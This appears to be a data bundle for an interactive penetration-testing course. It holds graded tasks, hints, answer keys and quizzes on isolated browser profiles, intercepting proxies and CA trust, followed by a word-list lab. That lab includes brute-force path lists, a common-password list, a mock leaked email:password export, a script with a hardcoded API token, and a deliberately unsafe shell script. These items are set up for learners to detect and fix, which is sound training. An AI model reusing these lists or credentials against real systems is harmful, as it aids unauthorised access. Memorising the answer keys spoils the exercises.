.*telemetry=off/)",see:{t:"Profiles: a room for each client",id:"s-profiles-a-room-for-each-client"},near:[{k:"if",cond:"profileLike(default, /passwords=off/)",html:"You have changed the profile <code>default</code>. That is not wrong, but the task is about <code>northpier</code>."},{k:"if",cond:"profileLike(northpier, /passwords=off .*telemetry=on/) || profileLike(northpier, /passwords=on .*telemetry=off/)",html:"One of the two is still on."}],hints:["Choose <code>northpier</code> on the left, tab General.","There are three switches. Two of them are named in the task.","Switch off &quot;Ask to save logins and passwords&quot; and &quot;Send technical data to the maker of the browser&quot;."],learnHtml:"Browsers want to be helpful. In a test, that help becomes a leak: a saved password of the client, or an address in a crash report.",answer:{steps:["Switch off &quot;Ask to save logins and passwords&quot; and &quot;Send technical data to the maker of the browser&quot;."]},titleHtml:"Switch off for <code>northpier</code>: saving passwords, and sending technical data to the maker of the browser"},{id:"proxy",title:"Send this profile through **Sluice**, the proxy on this computer. The address stands in the settings of Sluice",detail:"Network settings of the profile, Manual proxy configuration.",type:"simulated_state",condition:"profileLike(northpier, /\\(works\\)/)",see:{t:"The proxy",id:"s-the-proxy"},near:[{k:"if",cond:"profileLike(northpier, /proxy=127\\.0\\.0\\.1:8080/)",html:"8080 is the port of many other proxies. Sluice uses 8118, as its settings say."},{k:"if",cond:"profileLike(default, /\\(works\\)/)",html:"That was the profile <code>default</code>. Now your private mail runs through the proxy. Set it back to &quot;No proxy&quot;, and choose <code>northpier</code>."},{k:"if",cond:"profileLike(northpier, /proxy=:/)",html:"The fields are still empty. Fill them in, and press OK."}],hints:["Tab Network settings, then &quot;Manual proxy configuration&quot;.","Open Sluice, tab Settings: it listens on 127.0.0.1, and the port stands next to it.","HTTP proxy <code>127.0.0.1</code>, port <code>8118</code>, then OK."],learnHtml:"The proxy is set in this profile only. Your other profile, the updates and the chat go on without it.",answer:{steps:["HTTP proxy <code>127.0.0.1</code>, port <code>8118</code>, then OK."]},titleHtml:"Send this profile through <strong>Sluice</strong>, the proxy on this computer. The address stands in the settings of Sluice",detailHtml:"Network settings of the profile, Manual proxy configuration."},{id:"warn",title:"Open `https://stage.northpier.example/` in Tidebrowser. It warns you. Which authority has signed the certificate?",type:"answer_submitted",prompt:"Name of the authority",accept:["Sluice Interception CA","Sluice Interception","Sluice"],see:{t:"The certificate of the proxy",id:"s-the-certificate-of-the-proxy"},near:[{k:"ans",v:"Lighthouse Root CA X1",html:"That one signs the real certificate. With the proxy in between, you see another one."},{k:"ans",v:"stage.northpier.example",html:"That is the name on the certificate. Who has signed it?"}],hints:["Open Tidebrowser. The link to the test system is on the start page, or type the address.","The warning says who has signed the certificate.","It was signed by the <strong>Sluice Interception CA</strong>."],learnHtml:"Your browser protects you from somebody who stands between you and the website. This time, that somebody is you. Read the warning as if you did not know it.",answer:{v:"Sluice Interception CA"},titleHtml:"Open <code>https://stage.northpier.example/</code> in Tidebrowser. It warns you. Which authority has signed the certificate?"},{id:"ca",title:"That is your own proxy. Import `~/sluice-ca.crt` as an authority, but only into the profile `northpier`",type:"simulated_state",condition:"profileLike(northpier, /trust=\\[Sluice Interception CA\\]/)",see:{t:"The certificate of the proxy",id:"s-the-certificate-of-the-proxy"},near:[{k:"if",cond:"profileLike(northpier, /trust=\\[\\]/)",html:"Choose the profile <code>northpier</code> on the left first, then the tab Certificates."}],hints:["Tab Certificates in the profile <code>northpier</code>.","The file lies in your home folder: <code>~/sluice-ca.crt</code>.","Type <code>~/sluice-ca.crt</code> into the field and press <strong>Import</strong>."],learnHtml:"Whoever has the key of a trusted authority can pretend to be any website to you. For a profile that sees only one test system, that is fine. For the profile with your bank it is not.",answer:{steps:["Type <code>~/sluice-ca.crt</code> into the field and press <strong>Import</strong>."]},titleHtml:"That is your own proxy. Import <code>~/sluice-ca.crt</code> as an authority, but only into the profile <code>northpier</code>"},{id:"load",title:"Load the page again. This time it opens without a warning, and Sluice sees it",type:"simulated_state",condition:"profileLike(northpier, /trust=\\[Sluice/) && sinceLike(ca, /^browser\\+sluice GET https:\\/\\/stage\\.northpier\\.example\\/ 200/)",see:{t:"The certificate of the proxy",id:"s-the-certificate-of-the-proxy"},near:[{k:"if",cond:"tide.proxy == off",html:"Sluice is not connected to the browser any more. Look at the network settings of the profile."}],hints:["Go to Tidebrowser and load the page again.","If you closed the window, launch the profile once more. The address is <code>https://stage.northpier.example/</code>.","Press the round arrow, or type <code>https://stage.northpier.example/</code> and press Enter."],learnHtml:"Now everything is connected: the browser trusts the proxy, the proxy talks to the server, and you can read along.",answer:{steps:["Press the round arrow, or type <code>https://stage.northpier.example/</code> and press Enter."]},titleHtml:"Load the page again. This time it opens without a warning, and Sluice sees it"},{id:"soft",title:"In Sluice, look into the history and the answer of the start page. Which program and version does the server name in `X-Powered-By`?",type:"answer_submitted",prompt:"Name and version",accept:["Quayside 2.1.4","quayside/2.1.4"],see:{t:"What the proxy sees, and the scope",id:"s-what-the-proxy-sees-and-the-scope"},near:[{k:"ans",v:"nginx/1.24.0 (Ubuntu)",html:"That is the line <code>Server</code>. Look for <code>X-Powered-By</code>."}],hints:["Sluice, tab History. Click the row with the start page of stage.northpier.example.","The answer begins with headers. Look for <code>X-Powered-By</code>.","It says <strong>Quayside 2.1.4</strong>."],learnHtml:"In the history, you see what the browser never shows. Servers like to tell which program they run, and that is useful for you and for everybody who wants to attack them.",answer:{v:"Quayside 2.1.4"},titleHtml:"In Sluice, look into the history and the answer of the start page. Which program and version does the server name in <code>X-Powered-By</code>?"},{id:"foreign",title:"The history shows a second host, which does not belong to Northpier and is not in the scope. Which one?",type:"answer_submitted",prompt:"Host",accept:["stats.other-firm.example","https://stats.other-firm.example"],see:{t:"What the proxy sees, and the scope",id:"s-what-the-proxy-sees-and-the-scope"},near:[{k:"ans",v:"stage.northpier.example",html:"That is the test system itself. There is another one."}],hints:["Compare the names of the hosts in the history.","One of them delivers a script that counts visitors.","It is <strong>stats.other-firm.example</strong>."],learnHtml:"You typed one address, and the browser asked two hosts. That is normal for websites, and it is a trap for testers: this host has not agreed to anything.",answer:{v:"stats.other-firm.example"},titleHtml:"The history shows a second host, which does not belong to Northpier and is not in the scope. Which one?"},{id:"curl",title:"Programs can use the proxy as well. Send one request with `curl` through Sluice, and let `curl` trust `~/sluice-ca.crt` for it",type:"simulated_state",condition:"sentLike(/^curl\\+sluice \\w+ https:\\/\\/stage\\.northpier\\.example\\S* 200/) && typed(/--cacert/)",see:{t:"The proxy",id:"s-the-proxy"},near:[{k:"cmd",re:"curl .*-k",fl:"",html:"<code>-k</code> switches all checks off. It works, but one day you will use it where a warning would have saved you. Take <code>--cacert ~/sluice-ca.crt</code>."},{k:"cmd",re:"curl .*-x (?!.*--cacert)",fl:"",html:"The proxy works, but curl does not trust its certificate. Add <code>--cacert ~/sluice-ca.crt</code>."},{k:"cmd",re:"curl --cacert \\S+ https",fl:"",html:"Now add the proxy: <code>-x http://127.0.0.1:8118</code>."}],hints:["<code>-x</code> names the proxy, and <code>--cacert</code> the authority that this one command shall trust.","The proxy is <code>http://127.0.0.1:8118</code>, the file is <code>~/sluice-ca.crt</code>.","<code>curl -x http://127.0.0.1:8118 --cacert ~/sluice-ca.crt https://stage.northpier.example/robots.txt</code>"],learnHtml:"What <code>curl</code> does can also go through the proxy. Then all your requests stand in one history, no matter which program made them.",answer:{cmds:["curl -x http://127.0.0.1:8118 --cacert ~/sluice-ca.crt https://stage.northpier.example/robots.txt"]},titleHtml:"Programs can use the proxy as well. Send one request with <code>curl</code> through Sluice, and let <code>curl</code> trust <code>~/sluice-ca.crt</code> for it"},{id:"ext",title:"Extensions for `northpier`: install the one that shows headers and sees only the page on which you click it. Nothing else",type:"simulated_state",condition:"profileLike(northpier, /addons=\\[headers\\]/)",see:{t:"Extensions",id:"s-extensions"},near:[{k:"if",cond:"profileLike(northpier, /addons=\\[.*helper/)",html:"&quot;ALL IN ONE&quot; may read every page, every cookie, and talk to other programs. It was made last Saturday by nobody you know. Remove it."},{k:"if",cond:"profileLike(northpier, /addons=\\[.*blocker/)",html:"A good extension for private use, but it reads all pages and changes what you see. In a test, you want to see the page as it is."},{k:"if",cond:"profileLike(northpier, /addons=\\[.*coupon/)",html:"A finder of discounts has no place in a test."},{k:"if",cond:"profileLike(default, /addons=\\[.*headers/)",html:"You have added it to <code>default</code>. Choose <code>northpier</code> on the left."}],hints:["Choose <code>northpier</code>, tab Extensions. Read the lists below each name.","The right one has a single permission, and only for the page on which you click.","Switch on <strong>Header Lamp</strong>, and nothing else."],learnHtml:"Four extensions, and their permissions tell you what they could do. The name and the number of stars tell you nothing.",answer:{steps:["Switch on <strong>Header Lamp</strong>, and nothing else."]},titleHtml:"Extensions for <code>northpier</code>: install the one that shows headers and sees only the page on which you click it. Nothing else"},{id:"old",title:"Now the profile `default`: two things there are dangerous. Remove the extension that sells what it sees, and the authority of the proxy",type:"simulated_state",condition:"profileLike(default, /trust=\\[\\] addons=\\[(?!.*coupon)/)",see:{t:"Extensions",id:"s-extensions"},near:[{k:"if",cond:"profileLike(default, /trust=\\[\\]/) && profileLike(default, /coupon/)",html:"The authority is gone. Now the extension that sells what it sees: read the lines under the names."},{k:"if",cond:"profileLike(default, /trust=\\[S/) && !profileLike(default, /coupon/)",html:"The extension is gone. Now the tab Certificates."}],hints:["Choose the profile <code>default</code>. Look at the tabs Certificates and Extensions.","In Certificates, press &quot;Delete or distrust&quot;. In Extensions, switch the bad one off.","Remove <strong>Sluice Interception CA</strong> and <strong>Coupon Finder</strong>. Quiet Pages may stay."],learnHtml:"Somebody has imported the authority of the proxy into the everyday profile, &quot;only for a moment&quot;. And an extension that was sold to a new owner reads every page there, the bank included.",answer:{steps:["Remove <strong>Sluice Interception CA</strong> and <strong>Coupon Finder</strong>.","Quiet Pages may stay."]},titleHtml:"Now the profile <code>default</code>: two things there are dangerous. Remove the extension that sells what it sees, and the authority of the proxy"},{id:"end",title:"The job is done. Launch `default` again, and remove the profile `northpier` with everything in it",type:"simulated_state",condition:"noprofile(northpier) && profile.on == default",see:{t:"Profiles: a room for each client",id:"s-profiles-a-room-for-each-client"},near:[{k:"if",cond:"profile.on == default && profile(northpier)",html:"<code>default</code> is in use again. Now choose <code>northpier</code> and remove it."},{k:"if",cond:"profile.on == northpier",html:"<code>northpier</code> is still in use. Launch <code>default</code> first."}],hints:["A profile in use cannot be removed. Launch another one first.","Choose <code>default</code>, press Launch. Then choose <code>northpier</code>, tab General, and press <strong>Remove</strong>.","<code>default</code>: Launch profile in the browser. <code>northpier</code>: Remove."],learnHtml:"One click, and the cookies, the history, the certificate and the settings of this job are gone. Try that with one browser for everything.",answer:{steps:["<code>default</code>: Launch profile in the browser.","<code>northpier</code>: Remove."]},titleHtml:"The job is done. Launch <code>default</code> again, and remove the profile <code>northpier</code> with everything in it"}],flags:[],quiz:[{id:"q1",prompt:"Why one browser profile for each client?",options:["Because it makes pages load faster","Cookies and certificates of one client never meet those of another","Because a browser can only open ten tabs","Because the proxy can only work for one client, and has to be restarted"],correct:1,explanation:"And at the end of the job you delete one profile, and nothing is left. A private window is not enough: it shares extensions and certificates in many browsers.",promptHtml:"Why one browser profile for each client?",optionsHtml:["Because it makes pages load faster","Cookies and certificates of one client never meet those of another","Because a browser can only open ten tabs","Because the proxy can only work for one client, and has to be restarted"],explHtml:"And at the end of the job you delete one profile, and nothing is left. A private window is not enough: it shares extensions and certificates in many browsers."},{id:"q2",prompt:"What does it mean when your browser trusts the authority of a proxy?",options:["The proxy may read and change all files in your home folder, until you remove it","All websites are encrypted twice","Whoever has the key of this authority can pretend to be any website to you"],correct:2,explanation:"That is exactly what the proxy needs to do for you. So trust it only in the profile for testing, and use an authority that was made on your own computer and nowhere else.",promptHtml:"What does it mean when your browser trusts the authority of a proxy?",optionsHtml:["The proxy may read and change all files in your home folder, until you remove it","All websites are encrypted twice","Whoever has the key of this authority can pretend to be any website to you"],explHtml:"That is exactly what the proxy needs to do for you. So trust it only in the profile for testing, and use an authority that was made on your own computer and nowhere else."},{id:"q3",prompt:"An extension asks for `Access your data for all websites`. What can it do?",options:["Only block advertising","Nothing, before you click on it","Read and change everything on every page, also in your mail and your bank","See the addresses of all pages that you visit, but not what is in them or what you type"],correct:2,explanation:"Some good extensions need this right. That is why the maker matters so much, and why extensions that change owners are a risk.",promptHtml:"An extension asks for <code>Access your data for all websites</code>. What can it do?",optionsHtml:["Only block advertising","Nothing, before you click on it","Read and change everything on every page, also in your mail and your bank","See the addresses of all pages that you visit, but not what is in them or what you type"],explHtml:"Some good extensions need this right. That is why the maker matters so much, and why extensions that change owners are a risk."},{id:"q4",prompt:"Your proxy shows requests to a host that is not in the scope, because a page loads a script from it. What do you do?",options:["Block the whole page","Leave it alone, and set the scope in the proxy","Test it as well, since the client uses it on his page"],correct:1,explanation:"A browser loads things from everywhere. The proxy must not send its tests there. A scope filter in the proxy is the guard from lab 1 for the browser.",promptHtml:"Your proxy shows requests to a host that is not in the scope, because a page loads a script from it. What do you do?",optionsHtml:["Block the whole page","Leave it alone, and set the scope in the proxy","Test it as well, since the client uses it on his page"],explHtml:"A browser loads things from everywhere. The proxy must not send its tests there. A scope filter in the proxy is the guard from lab 1 for the browser."},{id:"q5",prompt:"The browser shows a certificate warning while the proxy is running. What is the wrong reaction?",options:["Get used to clicking warnings away","Look who has signed the certificate","Import the authority of your own proxy into this profile"],correct:0,explanation:"One day the warning will be real. When everything is set up properly, there is none, and each new one deserves your attention.",promptHtml:"The browser shows a certificate warning while the proxy is running. What is the wrong reaction?",optionsHtml:["Get used to clicking warnings away","Look who has signed the certificate","Import the authority of your own proxy into this profile"],explHtml:"One day the warning will be real. When everything is set up properly, there is none, and each new one deserves your attention."}],groups:[{title:"A room for the client",checks:["count","new","calm"]},{title:"The proxy",checks:["proxy","warn","ca","load","soft","foreign","curl"]},{title:"Clean up",checks:["ext","old","end"]}],walk:`<ol>
<li>Choose <code>default</code> in Tidebrowser Profiles and read the number of cookies.</li>
<li>Create <code>northpier</code>, and press &quot;Launch profile in the browser&quot;.</li>
<li>General: two switches off.</li>
<li>Network settings: manual, <code>127.0.0.1</code>, port <code>8118</code>, OK.</li>
<li>Open the test system, and read the warning.</li>
<li>Certificates: import <code>~/sluice-ca.crt</code>.</li>
<li>Load the page again.</li>
<li>Sluice, History: open the row of the start page, and read the answer.</li>
<li>Look at the other hosts in the history.</li>
<li><code>curl -x ... --cacert ...</code></li>
<li>Extensions of <code>northpier</code>: only Header Lamp.</li>
<li>Profile <code>default</code>: remove Coupon Finder and the authority.</li>
<li>Launch <code>default</code>, and remove <code>northpier</code>.</li>
</ol>
`,lessonHtml:`<p>Your browser knows more about you than your diary: it is signed in to your mail, your bank and the systems of three clients. If you test with the same browser, everything mixes. The cookie of one client is sent in the test of another, a private tab ends up in a report, and an extension reads along. So the browser gets the same treatment as the lab: separate rooms.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How profiles keep clients and private life apart</li>
<li>How to send exactly one profile through a proxy</li>
<li>What you allow when you trust the authority of a proxy</li>
<li>How to judge an extension before you install it</li>
</ul>
<h2 id="s-profiles-a-room-for-each-client">Profiles: a room for each client</h2>
<p>A <strong>profile</strong> is a complete browser of its own: cookies, history, saved passwords, extensions, settings and trusted certificates. In Firefox the page is called <code>about:profiles</code>, and Chrome has it behind the round picture in the corner. Tidebrowser Profiles in this lab shows the same things.</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Private window</th>
<th>Profile</th>
<th>Virtual machine</th>
</tr>
</thead>
<tbody><tr>
<td>Own cookies</td>
<td>yes, until you close it</td>
<td>yes, they stay</td>
<td>yes</td>
</tr>
<tr>
<td>Own extensions and settings</td>
<td>no</td>
<td><strong>yes</strong></td>
<td>yes</td>
</tr>
<tr>
<td>Own trusted certificates</td>
<td>no</td>
<td>yes in Firefox. Chrome and Edge can use the store of the system for all profiles</td>
<td>yes</td>
</tr>
<tr>
<td>Good for</td>
<td>a quick look</td>
<td>one client</td>
<td>one client with sensitive data</td>
</tr>
</tbody></table></div>
<p>A good habit: a profile <code>northpier</code> for the client, with another colour, so that you see at once where you are. At the end of the job you delete it.</p>
<p>In a testing profile, switch off:</p>
<ul>
<li><strong>saving passwords</strong>. They belong into a password manager (lab 10)</li>
<li><strong>technical data and crash reports</strong> to the maker of the browser. They can contain addresses of the client</li>
<li>automatic sign-in to a browser account that would copy the history into a cloud</li>
</ul>
<h2 id="s-the-proxy">The proxy</h2>
<p>You know the intercepting proxy from module 14. Here, the question is how to connect it properly. A proxy listens on your own computer, at an address like <code>127.0.0.1</code> and a port. Sluice uses port <strong>8118</strong>, others often use 8080.</p>
<p>Set the proxy <strong>in the profile</strong>, not for the whole system. Otherwise your updates, your chat and your mail also run through it, and land in the history that you later hand over as evidence.</p>
<p>If the port is wrong, or the proxy is not running, no page loads: &quot;The proxy server is refusing connections.&quot;</p>
<h2 id="s-the-certificate-of-the-proxy">The certificate of the proxy</h2>
<p>With https, a proxy sees only noise. To read it, the proxy stands in the middle and shows the browser a certificate that it has made itself, signed by its own <strong>authority</strong> (CA). Your browser does not know this authority, so it warns. That is exactly right.</p>
<p>You can now import the authority. Know what you do: <strong>whoever has the secret key of an authority that you trust can pretend to be any website to you.</strong> Your bank as well. So:</p>
<ol>
<li>Import it only into the profile for testing.</li>
<li>Use the authority that the proxy has made <strong>on your computer</strong>. Never import one that somebody has sent you.</li>
<li>Do not copy it to colleagues. Everybody makes his own.</li>
<li>Remove it when the job is done. The deleted profile takes it along.</li>
<li>Do not get used to clicking warnings away. With a proper setup there are none, and each new one means something.</li>
</ol>
<p>Programs can use the proxy, too:</p>
<pre><code class="language-bash">curl -x http://127.0.0.1:8118 --cacert ~/sluice-ca.crt https://stage.northpier.example/
</code></pre>
<p><code>-x</code> names the proxy. <code>--cacert</code> trusts this authority for one single command. <code>-k</code> would switch every check off, and that is a bad habit.</p>
<h2 id="s-what-the-proxy-sees-and-the-scope">What the proxy sees, and the scope</h2>
<p>A page loads parts from everywhere: fonts, scripts, counters. In the history of the proxy, foreign hosts appear, although you never typed their names. They are <strong>not in your scope</strong>. All proxies can be told which hosts belong to the test, and hide or block the rest. Set that up first. It is the guard of lab 1 for your browser.</p>
<p>The history also shows what the server tells about itself. A header like <code>X-Powered-By: Quayside 2.1.4</code> is for nobody but you.</p>
<h2 id="s-extensions">Extensions</h2>
<p>An extension is a program that runs inside your browser. Its <strong>permissions</strong> say how much it can see:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Permission</th>
<th>What it means</th>
</tr>
</thead>
<tbody><tr>
<td>Access the page in the current tab, only when you click</td>
<td>small, good</td>
</tr>
<tr>
<td>Access your data for all websites</td>
<td>reads and changes <strong>everything</strong>, also in your mail</td>
</tr>
<tr>
<td>Read all cookies</td>
<td>can take over every session</td>
</tr>
<tr>
<td>Exchange messages with programs other than the browser</td>
<td>can leave the browser</td>
</tr>
</tbody></table></div>
<p>Before you install one, ask:</p>
<ul>
<li>Do I need it at all? Many things are in the DevTools already.</li>
<li>Who made it, since when, and is the source open?</li>
<li>Has it been <strong>sold</strong>? Popular extensions are bought by firms that then add advertising or spying. The next automatic update brings it to all users.</li>
<li>Does the permission fit the purpose? A finder of discounts does not need your history.</li>
</ul>
<p>In a testing profile, two or three extensions are enough. Extensions are updated by themselves, and each one is a part of your toolkit: write it into the inventory.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://support.mozilla.org/en-US/kb/profile-manager-create-remove-switch-firefox-profiles" target="_blank" rel="noopener noreferrer">Firefox: Profile Manager</a></li>
<li><a href="https://support.mozilla.org/en-US/kb/permission-request-messages-firefox-extensions" target="_blank" rel="noopener noreferrer">Firefox: extension permissions explained</a></li>
<li><a href="https://owasp.org/www-project-web-security-testing-guide/" target="_blank" rel="noopener noreferrer">OWASP Web Security Testing Guide</a></li>
<li><a href="https://attack.mitre.org/techniques/T1176/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK T1176, Software Extensions</a></li>
</ul>
`,module:"32-toolkit"},{schema_version:1,id:"08-wordlists",title:"Word lists and own scripts",summary:"Clean and merge word lists, fit them to a client, throw out what nobody may own, and put your own scripts into a repository that you could show to anybody.",track:"core",difficulty:"intermediate",estimated_minutes:55,tags:["word lists","bash","shellcheck","git","licences","secrets"],objectives:["Clean a word list and remove double lines","Make a list smaller so that it fits the target","Recognise data that you must not keep","Write a script that survives strange file names","Keep a repository without secrets"],standards:{mitre_attack:["T1595.003","T1110.003"],cwe:["CWE-798","CWE-78"],owasp:["A07:2021"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git","toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner/words",apps:["terminal","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From Simon Grant",body:"Here are my word lists. They grew over the years, so there is some dirt in them. Make one good list out of them, and please start a repository for our scripts. I want to be able to give it to a new colleague without being ashamed.",icon:"files"},git:{config:{"user.name":"Learner","user.email":"learner@saltmarsh.example","init.defaultBranch":"main"}},toolbox:{scripts:[{id:"mklist",path:"/home/learner/toolkit/bin/mklist",cwd:"/home/learner/toolkit",cases:[{id:"plain",run:`bin/mklist /tmp/mk1.txt samples/more.txt && cat /tmp/mk1.txt | tr '
' ' '`,code:0,out:"^ferry tide $"},{id:"space",run:"bin/mklist /tmp/mk2.txt 'samples/my words.txt' samples/more.txt && grep -c berth /tmp/mk2.txt",code:0,out:"^1$"},{id:"empty",run:"bin/mklist /tmp/mk3.txt 'samples/my words.txt' && grep -c '^$' /tmp/mk3.txt",code:"bad"},{id:"comment",run:"bin/mklist /tmp/mk4.txt 'samples/my words.txt' && grep -c '#' /tmp/mk4.txt",code:"bad"},{id:"outspace",run:"bin/mklist '/tmp/mk 5.txt' samples/more.txt && cat '/tmp/mk 5.txt' | wc -l",code:0,out:"^2$"}]}]},files:[{path:"/home/learner/words/lists/common.txt",age:30,content:`# common names of folders
# source: harbour-tools.example/lists, licence MIT
admin
login
api
backup
images
css
js
assets
static
upload
uploads
files
docs
help
about
contact
search
news
blog
forum
shop
cart
checkout
account
profile
settings
status
health
metrics
test
admin
test
# old and new
tests
old
new
tmp
temp
private
public
data
export
import
report
reports
invoice
invoices
orders
order
users
user
staff
office
intranet
mail
webmail
calendar
map
maps
timetable
schedule
tickets
login
reports
`},{path:"/home/learner/words/lists/harbour.txt",age:30,content:`berth\r
berths\r
manifest\r
manifests\r
crane\r
cranes\r
tide\r
tides\r
ferry\r
ferries\r
booking\r
bookings\r
timetable\r
schedule\r
depot\r
depots\r
container\r
containers\r
customs\r
quay\r
harbour\r
pilot\r
login\r
admin\r
office\r
staff\r
reports\r
`},{path:"/home/learner/words/lists/developers.txt",age:30,content:`.git
.env
.htaccess
robots.txt
sitemap.xml
server-status
phpinfo.php
config
config.php
config.old

backup.zip
dump.sql
api
v1
v2
swagger
graphql
debug

console
admin
login
test
static
assets
`},{path:"/home/learner/words/passwords/seen-often.txt",age:30,content:`summer2026
welcome1
harbour1
password1
letmein
northpier
ferry2026
qwertyuiop
bookings!
Summer2026!
captain-morrow
123456789
welcome1
summer2026
northpier2026
iloveferries
lighthouse
dragon
football
sunshine
monkey
seagull-on-the-roof
isleofmarrow
welcome2026!
harbour1
ferrytickets
autumn2026
changeme
changeme123
Northpier#1
blue-boat-sails-early
tidetable
admin1234
northpier
letmein
`},{path:"/home/learner/words/passwords/export-2025.txt",age:30,content:`anna.w@mail.example:Kettle-and-Sea9
b.hughes@mail.example:rover2019
carol.t@post.example:Willow!44
dan.price@mail.example:harbour1
elsie.m@post.example:elsie1951
frank.b@mail.example:tuesday-tuesday
`},{path:"/home/learner/words/lists/SOURCES.md",age:30,content:`# Where do the lists come from?

| File | Source | Licence |
|---|---|---|
| common.txt | harbour-tools.example/lists | MIT |
| harbour.txt | our own, from the website of a port | own |
| developers.txt | boatyard.example/larsson/dev-words | CC BY-SA 4.0 |
| university-list.txt (not here yet) | uni-westmoor.example | research only, no commercial use |
`},{path:"/home/learner/toolkit/README.md",age:30,content:`# Toolkit of the team

Scripts in bin, lists in lists. Nothing of a client, no passwords, no keys.
`},{path:"/home/learner/toolkit/bin/notify.sh",age:30,content:`#!/bin/bash
# Tells the team chat that a scan has finished
chat_token="byp_7Kq2mXv9RtLw4ZpNc8Hs1YbGd6Fj3UaEo5Ti"
curl -s -H "Authorization: Bearer $chat_token" -d "text=$1" https://chat.saltmarsh.example/send
`,mode:"755"},{path:"/home/learner/toolkit/bin/mklist",age:30,content:`#!/bin/bash
# mklist: makes one clean word list out of several
# Use: mklist OUTPUT INPUT...
out=$1
shift
cat $@ | tr -d "\\r" | sort -u > $out
`,mode:"755"},{path:"/home/learner/toolkit/samples/my words.txt",age:30,content:`berth
ferry

# a comment
berth
`},{path:"/home/learner/toolkit/samples/more.txt",age:30,content:`tide\r
ferry\r
`}]},checks:[{id:"total",title:"Three lists lie in `lists`. How many lines do `common.txt`, `harbour.txt` and `developers.txt` have together?",type:"answer_submitted",prompt:"Number",accept:["119"],see:{t:"Dirt in lists",id:"s-dirt-in-lists"},near:[{k:"cmd",re:"^wc -l lists\\/\\*$",fl:"",html:"With <code>*</code> alone, the file <code>SOURCES.md</code> is counted as well. Take <code>lists/*.txt</code>."}],hints:["<code>wc -l</code> counts lines.","Send all three files through one pipe: <code>cat lists/*.txt | wc -l</code>. The star with <code>.txt</code> leaves out <code>SOURCES.md</code>.","There are <strong>119</strong> lines."],learnHtml:"First count, so that you can see later what the cleaning has changed.",answer:{v:"119"},titleHtml:"Three lists lie in <code>lists</code>. How many lines do <code>common.txt</code>, <code>harbour.txt</code> and <code>developers.txt</code> have together?"},{id:"crlf",title:"One of the three comes from a Windows computer: its lines end differently. Which file is it?",type:"answer_submitted",prompt:"File",accept:["harbour.txt","lists/harbour.txt","harbour"],see:{t:"Dirt in lists",id:"s-dirt-in-lists"},near:[{k:"ans",v:"developers.txt",html:"That one has empty lines, but normal line ends. Ask <code>file</code>."}],hints:["<code>file</code> tells you which kind of text a file is.","<code>file lists/*.txt</code>, and look for &quot;CRLF&quot;.","It is <strong>harbour.txt</strong>."],learnHtml:"Windows ends a line with two signs, <code>\\r\\n</code>, Linux with one. The extra one is invisible, but a tool would ask the server for <code>berth</code> plus this sign, and nothing would ever be found.",answer:{v:"harbour.txt"},titleHtml:"One of the three comes from a Windows computer: its lines end differently. Which file is it?"},{id:"fix",title:"Repair it, so that the lines end like in the other two",type:"simulated_state",condition:`has(/home/learner/words/lists/harbour.txt, /^berth
berths
/) && !has(/home/learner/words/lists/harbour.txt, /\r/)`,see:{t:"Dirt in lists",id:"s-dirt-in-lists"},near:[{k:"cmd",re:"^sed 's.*harbour",fl:"",html:"Without <code>-i</code>, sed only prints the result and leaves the file as it was."},{k:"cmd",re:"tr -d .*harbour\\.txt *> *lists\\/harbour\\.txt",fl:"",html:"The shell empties the file before <code>tr</code> can read it. Use the reset button of the lab, and <code>sed -i</code>."},{k:"if",cond:"has(/home/learner/words/lists/harbour.txt, /berthberths/)",html:"Now all words stand in one line. You have removed too much. Use the reset button of the lab."}],hints:["<code>sed -i</code> changes a file in place. The sign is written as <code>\\r</code>, and <code>$</code> means the end of the line.","<code>dos2unix</code> would do it too, if it were installed.","<code>sed -i &#39;s/\\r$//&#39; lists/harbour.txt</code>"],learnHtml:"One invisible sign at the end of each line has to go. After that, a word from this file looks the same to the computer as the same word from the other files.",answer:{cmds:["sed -i 's/\\r$//' lists/harbour.txt"]},titleHtml:"Repair it, so that the lines end like in the other two"},{id:"merge",title:"Make one list `web.txt` out of the three: sorted, every word once, no comments, no empty lines",type:"simulated_state",condition:"wordsok(/home/learner/words/web.txt, 1, 40, 97) && !has(/home/learner/words/web.txt, /#/)",see:{t:"Dirt in lists",id:"s-dirt-in-lists"},near:[{k:"if",cond:"exists(/home/learner/words/web.txt) && has(/home/learner/words/web.txt, /#/)",html:"There are still comments in it. <code>grep -v &#39;^#&#39;</code> leaves them out."},{k:"if",cond:"exists(/home/learner/words/web.txt) && has(/home/learner/words/web.txt, /^\\n|\\n\\n/)",html:"There is still an empty line in it. <code>grep -v &#39;^$&#39;</code> leaves it out."},{k:"if",cond:"exists(/home/learner/words/web.txt) && has(/home/learner/words/web.txt, /\\r/)",html:"The invisible signs of harbour.txt are still in it. Do the step before once more, then this one."},{k:"cmd",re:"uniq(?! -)",fl:"",html:"<code>uniq</code> sees only double lines that stand next to each other. Sort first, or use <code>sort -u</code>."}],hints:["Read all three with <code>cat</code>. <code>grep -v</code> leaves lines out: <code>&#39;^#&#39;</code> are the comments, <code>&#39;^$&#39;</code> the empty lines.","At the end, <code>sort -u</code> sorts them and keeps every line once.","<code>cat lists/*.txt | grep -v &#39;^#&#39; | grep -v &#39;^$&#39; | sort -u &gt; web.txt</code>"],learnHtml:"Four small programs, joined by pipes, turn three dirty lists into one clean one. The more such lines you know, the fewer special tools you need.",answer:{cmds:["cat lists/*.txt | grep -v '^#' | grep -v '^$' | sort -u > web.txt"]},titleHtml:"Make one list <code>web.txt</code> out of the three: sorted, every word once, no comments, no empty lines"},{id:"time",title:"`README`s on the internet recommend lists with 220,000 words. Your client allows 20 requests in a second. How many hours would that take? Round to a whole number",type:"answer_submitted",prompt:"Hours",accept:["3","3 hours","3h","3.05","3.1"],see:{t:"Size and time",id:"s-size-and-time"},near:[{k:"ans",v:"11000",html:"Those are seconds. How many hours?"},{k:"ans",v:"183",html:"Those are minutes. How many hours?"}],hints:["220,000 words divided by 20 requests in a second gives seconds.","11,000 seconds. An hour has 3,600.","11,000 / 3,600 = 3.05, so about <strong>3</strong> hours."],learnHtml:"A number that you should have in your head before you press Enter.",answer:{v:"3"},titleHtml:"<code>README</code>s on the internet recommend lists with 220,000 words. 